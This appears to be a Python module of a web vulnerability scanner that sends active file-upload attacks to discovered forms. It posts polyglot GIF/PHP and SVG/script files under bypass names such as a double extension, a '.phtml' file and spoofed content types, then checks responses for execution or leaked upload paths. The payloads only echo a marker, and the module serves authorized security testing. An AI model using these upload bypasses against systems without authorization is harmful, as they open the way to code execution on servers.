"""Active multipart upload attacks with proof."""

import re
from urllib.parse import urljoin

from app.scanners.http_client import ScopedHttpClient
from app.scanners.types import ScanFinding

POLYGLOT_PHP = b"GIF89a<?php echo 'WEBAUDIT_UPLOAD'; ?>"
POLYGLOT_JS = b'GIF89a<script>/*WEBAUDIT_UPLOAD*/</script>'
LARGE_CHUNK = b"A" * 512_000

UPLOAD_PATH_RE = re.compile(
    r"(?:uploads?|files|media|attachments?)[/\\][\w.\-]+|"
    r'href=["\']([^"\']+\.(?:php|jsp|asp|aspx|gif|png))["\']',
    re.I,
)


def _upload_targets(endpoints: list, base_url: str) -> list[dict]:
    targets: list[dict] = []
    seen: set[str] = set()
    for ep in endpoints:
        for form in ep.forms or []:
            inputs = form.get("inputs") or []
            file_inputs = [
                i for i in inputs if (i.get("type") or "").lower() == "file" or "file" in (i.get("name") or "").lower()
            ]
            if not file_inputs and (form.get("enctype") or "").lower() != "multipart/form-data":
                continue
            action = form.get("action") or ep.url
            if not action.startswith("http"):
                action = urljoin(base_url, action)
            if action in seen:
                continue
            seen.add(action)
            field = (file_inputs[0].get("name") if file_inputs else None) or "file"
            targets.append({"url": action, "field": field, "method": (form.get("method") or "POST").upper()})
    return targets


async def check_file_upload_forms(
    http: ScopedHttpClient,
    endpoints: list,
    base_url: str = "",
) -> list[ScanFinding]:
    findings: list[ScanFinding] = []
    targets = _upload_targets(endpoints, base_url)

    upload_cases = [
        ("test.gif", POLYGLOT_PHP, "image/gif", "polyglot gif/php"),
        ("shell.php.jpg", POLYGLOT_PHP, "image/jpeg", "double extension"),
        ("test.phtml", POLYGLOT_PHP, "application/octet-stream", "phtml"),
        ("x.svg", POLYGLOT_JS, "image/svg+xml", "svg with script"),
    ]

    for target in targets[:8]:
        url = target["url"]
        field = target["field"]
        attack_log: list[dict] = []

        for filename, content, mime, label in upload_cases:
            files = {field: (filename, content, mime)}
            try:
                resp = await http.post(url, files=files)
            except Exception:
                continue

            body = resp.text or ""
            proof = None
            confirmed = False

            if "WEBAUDIT_UPLOAD" in body:
                proof = "Upload response reflects WEBAUDIT_UPLOAD marker (possible execution)"
                confirmed = True
            path_match = UPLOAD_PATH_RE.search(body)
            if path_match and resp.status_code in (200, 201):
                proof = f"Response leaks upload path: {path_match.group(0)[:120]}"
                confirmed = True

            attack_log.append(
                {
                    "variant": label,
                    "filename": filename,
                    "mime": mime,
                    "status": resp.status_code,
                    "confirmed": confirmed,
                }
            )

            if confirmed:
                findings.append(
                    ScanFinding(
                        title=f"File upload attack succeeded ({label})",
                        category="file-upload",
                        severity="critical",
                        description=f"Uploaded {filename} as {mime} to {url}; {proof}",
                        evidence={
                            "attack_type": "file_upload_active",
                            "url": url,
                            "field": field,
                            "filename": filename,
                            "mime": mime,
                            "variant": label,
                            "proof": proof,
                            "attempts": attack_log,
                            "confirmed": True,
                        },
                        reproduction_steps=[
                            f"POST {url} multipart field {field}",
                            f"Filename: {filename}, Content-Type: {mime}",
                        ],
                        confirmed=True,
                    )
                )
                break

        if not any(a.get("confirmed") for a in attack_log):
            files_big = {field: ("big.bin", LARGE_CHUNK, "application/octet-stream")}
            try:
                big_resp = await http.post(url, files=files_big)
                if big_resp.status_code in (200, 201):
                    findings.append(
                        ScanFinding(
                            title="Large file upload accepted (no size limit)",
                            category="file-upload",
                            severity="medium",
                            description="~500KB file accepted; server may lack upload limits.",
                            evidence={
                                "attack_type": "file_upload_active",
                                "url": url,
                                "status": big_resp.status_code,
                                "attempts": attack_log,
                                "confirmed": True,
                                "proof": "HTTP 200/201 for 512KB body",
                            },
                            reproduction_steps=[f"POST {url} with ~512KB file"],
                            confirmed=True,
                        )
                    )
            except Exception:
                pass

    return findings
